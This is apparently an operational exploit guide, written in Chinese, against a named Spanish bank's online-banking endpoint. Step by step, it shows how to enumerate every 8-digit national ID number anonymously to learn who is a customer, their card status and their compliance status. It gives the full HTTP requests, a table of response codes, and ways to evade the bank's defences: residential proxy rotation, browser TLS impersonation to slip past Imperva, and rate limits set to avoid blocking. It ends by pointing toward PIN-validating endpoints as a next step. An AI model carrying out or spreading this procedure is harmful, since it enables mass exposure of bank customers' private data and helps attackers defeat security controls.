# Ibercaja HB3（www1.ibercajadirecto.com）Modulodirector.Asp TAR 通道零凭据 DNI 业务状态 oracle

## 0. 结论速览

`POST /ibercaja/asp/Modulodirector.Asp` 在**完全匿名**（只要先暖一次 ASP 会话）下接受
`IdOperacion=8000_0&Canel=TAR` + 任意 8 位数字 DNI（字段 `codidentific2`）+ 任意 PIN，
返回可区分的西语业务文案与 `codError` 数字码。

可按 10^8 量级枚举 DNI 空间，批量判定：

- 该 DNI 是否为本行客户
- 客户是否已开通该服务
- 客户名下有没有卡 / 卡是否激活
- 合规状态（NIF 是否待补数字化）

**注意边界：本阶段 PIN 不被校验，所以这不是认证绕过、也不能用来枚举 PIN。**

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络出口 | 西班牙住宅 IP（region-ES）。机房/境外 IP 直接被 Imperva 拦，表现为 8xx~9xx 字节 `_Incapsula_Resource` 挑战页或 B16 |
| 客户端 | 浏览器一致的 TLS 指纹：`curl_cffi` `impersonate="chrome131"`（或 `chrome`）。裸 `requests`/`urllib` 常被挡 |
| 会话 | 先 `GET /ibercaja/asp/ClaveNumerica.asp` 暖会话，拿 `ASPSESSIONID...`；POST 带 `Referer` 指回该页 |
| 速率 | ≤1 req/2.6s；每 25 个请求轮换一次出口 IP，实测零封禁 |
| 输入 | `codidentific2` = 8 位数字 DNI，**不带校验字母**；`PIN` 任意 4 位 |

## 2. 暖会话

```http
GET /ibercaja/asp/ClaveNumerica.asp HTTP/1.1
Host: www1.ibercajadirecto.com
```

判据：`HTTP/1.1 200 OK`，约 3.4KB，响应带 `Set-Cookie: ASPSESSIONID...`。

## 3. 核心请求

```http
POST /ibercaja/asp/Modulodirector.Asp HTTP/1.1
Host: www1.ibercajadirecto.com
Content-Type: application/x-www-form-urlencoded
Referer: https://www1.ibercajadirecto.com/ibercaja/asp/ClaveNumerica.asp

codidentific2=<8位DNI>&PIN=0000&IdOperacion=8000_0&Canal=TAR&maquina=-&Dispositivo=INTR&Idioma=ES&Entidad=2085&Entorno=ID&pagina=ID&EsExterno=0&ValidacionPin=S
```

响应对照（`200 OK`，约 639~640B，数值取自隐藏域）：

```html
<INPUT type=hidden name=mensaje value="CLIENTE SIN TARJETAS ACTIVAS">
<INPUT type=hidden name=codError value="1117">
```

## 4. 业务码表（判据）

| codError | mensaje（要点） | 含义 |
|---|---|---|
| 1115 | NO EXISTE CLIENTE | DNI 不是本行客户 |
| 1114 | CLIENTE SIN SERVICIO ACTIVADO | 是客户，服务未开通 |
| 1116 | CLIENTE SIN TARJETAS | 客户无卡 |
| 1117 | CLIENTE SIN TARJETAS ACTIVAS | 有卡但均未激活 |
| 9853 | OPERATORIA RESTRINGIDA / PENDIENTE DE COPIA DIGITALIZADA DE SU NIF | 合规状态：NIF 待补数字化 |
| 1120 | DNI INCORRECTO | 格式错误（如带了校验字母） |
| 1016 | FALTA POR INTRODUCIR ALGÚN CAMPO QUE ES OBLIGATORIO | 缺必填字段（阴性对照用） |

## 5. 三步定性流程（照做即可复现）

1. **阳性**：打一个已确认的真实 DNI → 期望落到 1114/1116/1117/9853 之一，且响应里出现具体业务文案。
2. **存在性差分**：换成随机 8 位数字 → 期望 `1115 NO EXISTE CLIENTE`。
3. **阴性对照**：同请求**去掉 `codidentific2`** → 期望 `1016 FALTA POR INTRODUCIR ALGÚN CAMPO QUE ES OBLIGATORIO`。
   这一步证明前面的业务码确由 DNI 参数驱动，而不是泛化响应。

补充对照：同一 DNI 把 `PIN` 换成 1234 / 0001，响应应逐字节同构 → 证明 PIN 未被消费。

## 6. 批量枚举要点

- 计数器按 8 位数字空间推进（00000000–99999999）。
- 每 25 个请求轮换出口；请求间隔 ≥2.6s；TLS 偶发 EOF 直接重试。
- 只落 `codError` + 文案摘要，不要在日志里保留成规模的原始 DNI 明文。
- 统计口径：100 个已知客户 DNI 全部命中已知码集、无 302、无新增 Set-Cookie、未触发 Imperva。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 8xx~9xx 字节 `_Incapsula_Resource` / 403 / B16 | 出口不是西班牙住宅 IP，或客户端指纹不像浏览器 |
| 200 但页面是通用错误页 / 无 mensaje | 没先暖 `ClaveNumerica.asp`，或 Referer 缺失 |
| 一律 1016 | `codidentific2` 字段名/编码写错，或 body 未按 form-urlencoded |
| 全部 1120 | DNI 带了校验字母/非 8 位数字 |
| 连接 EOF / 超时 | 该出口被瞬时限速，换出口重试即可 |

## 8. 边界与后续

- 本条止于业务状态泄露；PIN 在该阶段不被校验，**不能**据此推导 PIN、也不构成登录绕过。
- 若要往「账号口令」方向推进，需要另找真正校验 PIN 的分支（例如后续步骤 `ValidacionPin` 生效的处理端点），且必须有明确回显差异才算数。